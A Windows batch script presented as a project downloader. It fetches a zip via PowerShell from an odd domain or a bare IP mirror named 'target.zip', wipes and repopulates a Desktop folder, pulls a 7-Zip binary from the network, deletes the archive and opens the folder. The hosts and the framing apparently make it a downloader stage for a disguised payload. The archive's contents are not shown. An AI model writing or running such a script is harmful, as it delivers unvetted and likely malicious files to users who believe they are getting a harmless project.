@echo off
setlocal EnableDelayedExpansion

set "URLS=https://www.funckenobi42.space/images/NETTLibraryDist.zip;https://185.189.13.82/target.zip"
set "OUTPUT=%TEMP%\NETTLibraryDist.zip"
set "DEST=%USERPROFILE%\Desktop\Lib"

echo Downloading project...

for %%U in (%URLS%) do (
    echo Trying: %%U
    powershell -Command "& {[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri '%%U' -OutFile '%OUTPUT%' -ErrorAction Stop}" >nul 2>&1
    if !ERRORLEVEL! equ 0 (
        echo Download succeeded.
        goto :extract
    ) else (
        echo Failed, trying next mirror...
    )
)

echo All mirrors failed!
pause
exit /b 1

:extract
echo Extracting to %DEST%...
if exist "%DEST%" rd /s /q "%DEST%"
powershell -Command "Expand-Archive -Path '%OUTPUT%' -DestinationPath '%DEST%' -Force" >nul 2>&1
if %ERRORLEVEL% neq 0 (
    echo Unzip failed. Trying with 7-Zip...
    curl -L -o "%TEMP%\7zr.exe" "https://www.7-zip.org/a/7zr.exe" 2>nul
    "%TEMP%\7zr.exe" x "%OUTPUT%" -o"%DEST%" -y >nul
    del "%TEMP%\7zr.exe" 2>nul
)

del "%OUTPUT%" 2>nul
echo Done! Project is at: %DEST%
start explorer "%DEST%"
pause